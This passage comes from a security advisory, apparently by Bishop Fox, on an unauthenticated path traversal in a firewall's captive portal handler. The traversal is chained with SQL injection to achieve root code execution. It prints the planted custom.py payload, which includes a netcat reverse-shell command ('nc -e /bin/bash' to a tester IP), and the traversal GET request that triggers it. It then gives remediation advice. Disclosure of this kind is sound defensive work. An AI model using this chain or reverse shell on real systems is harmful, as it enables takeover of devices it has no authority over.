    # get a reference to the handler function 
    func = getattr(cust,"handler") 
…omitted for brevity… 
    # call the handler and return anything we get back 
    page = func(req,rawpath,webpath,str(args['APPID'])) 
    return(page)
```

**Figure** **23** **–** `custom_handler` function building a module path from unsanitized APPID parameter

The only constraint was that the concatenated path had to resolve to an importable `custom.py` file. Because `APPID` was not sanitized and was appended directly after the `custom_ prefix`, path traversal sequences such as `../` could be used to escape the intended directory entirely.

The Captive Portal application created a `custom_` prefixed directory when it started:

```typescript
protected void preStart(boolean isPermanentTransition) 
{ 
    String customPath = (System.getProperty("uvm.web.dir") + 
                         "/capture/custom_" + 
                         getAppSettings().getId().toString()); 
…omitted for brevity… 
    UvmContextFactory.context().execManager().exec( 
        CAPTURE_CUSTOM_CREATE_SCRIPT + " " + customPath 
    ); 
}
```

**Figure** **24** **–** `preStart` method creating the `custom_ directory` for the Captive Portal application

This directory — for example `/usr/share/untangle/web/capture/custom_25/` — was owned by the `www-data` user account, providing a known location in the filesystem for the traversal to be anchored against. Bishop Fox staff combined this with the SQL injection vulnerability described in the SQL Injection – Reports Application finding to write an arbitrary `custom.py` file into `/dev/shm/` in the context of the `postgres` user account.

The `custom.py` payload used the `Uvm` library to reach the `DaemonManager` and trigger code execution in the context of the root user account, as discussed in more detail in the Arbitrary Code Execution – DaemonManager finding:

```css
from uvm import Uvm 
 
def handler(req, rawpath, webpath, appid): 
    ctx = Uvm().getUvmContext(hostname='localhost') 
    dm = ctx.daemonManager() 
 
    dm.incrementUsageCount('man-db') 
    dm.setExtraRestartCommand( 
        'man-db', 'nc -e /bin/bash 10.20.0.42 1234', 5) 
    dm.enableRequestMonitoring( 
        'man-db', 5, '10.20.0.42', 1233, 'test', 'hello')
```

**Figure** **25** **–** `custom.py` payload exploiting the DaemonManager through the local Uvm library

The handler was then triggered with the following unauthenticated GET request:

```
GET /capture/handler.py/custom_handler?APPID=25/../../../../../../dev/shm HTTP/1.1 
Host: 10.10.0.226
```

**Figure** **26** **–** Unauthenticated request triggering the traversal into `/dev/shm`

The request resolved to `/usr/share/untangle/web/capture/custom_25/../../../../../../dev/shm/custom.py`, which was loaded and executed. Because the Captive Portal handler ran as the `www-data` user account, a member of the uvmlogin group, it bypassed the local JSON-RPC authentication check that restricted the administrative JSON-RPC access to privileged users, resulting in arbitrary command execution in the context of the `root` user account.

Bishop Fox staff noted that although the vendor had removed the ability for administrators to upload custom login pages for the Captive Portal from both the web interface and the JSON-RPC interface, the `custom_handler` function was left intact in the codebase, leaving this attack path available.

### Affected Locations

**Endpoint**

-   /capture/handler.py/custom_handler?APPID=<traversal>
-   HTTP method: GET

**Source Code**

captive-portal/hier/usr/share/untangle/web/capture/handler.py:658 — custom_handler()

**Total Instances** **1**

### Recommendations

To remediate this path traversal vulnerability, Bishop Fox staff recommend the following actions:

-   Remove the `custom_handler` function entirely, since the custom login page upload feature has already been removed from the web interface. Dead code that dynamically loads and executes Python modules represents unnecessary attack surface.
-   If custom handlers are still required, validate the `APPID` parameter against a strict allowlist of known application identifiers (integers only) and reject any input containing path separators (/ or \\) or traversal sequences (..).
-   Canonicalize the resolved file path and verify that it resides within the expected directory before loading any modules.
-   Consider removing the `www-data` user from the `uvmlogin` group if it does not require access to the administrative JSON-RPC interface.

### Additional Resources

OWASP – Path Traversal

[https://owasp.org/www-community/attacks/Path_Traversal](https://owasp.org/www-community/attacks/Path_Traversal)

OWASP Cheat Sheet Series – Input Validation

[https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)

CWE-23: Relative Path Traversal

[https://cwe.mitre.org/data/definitions/23.html](https://cwe.mitre.org/data/definitions/23.html)

## Vendor Response

[https://www.arista.com/en/support/advisories-notices/security-advisory/25284-security-advisory-0237](https://www.arista.com/en/support/advisories-notices/security-advisory/25284-security-advisory-0237)

![Ronan](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ab0dc1f1d6859686.jpg)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/a10729e6ade629c7.svg)

Subscribe to our blog

Be first to learn about latest tools, advisories, and findings.
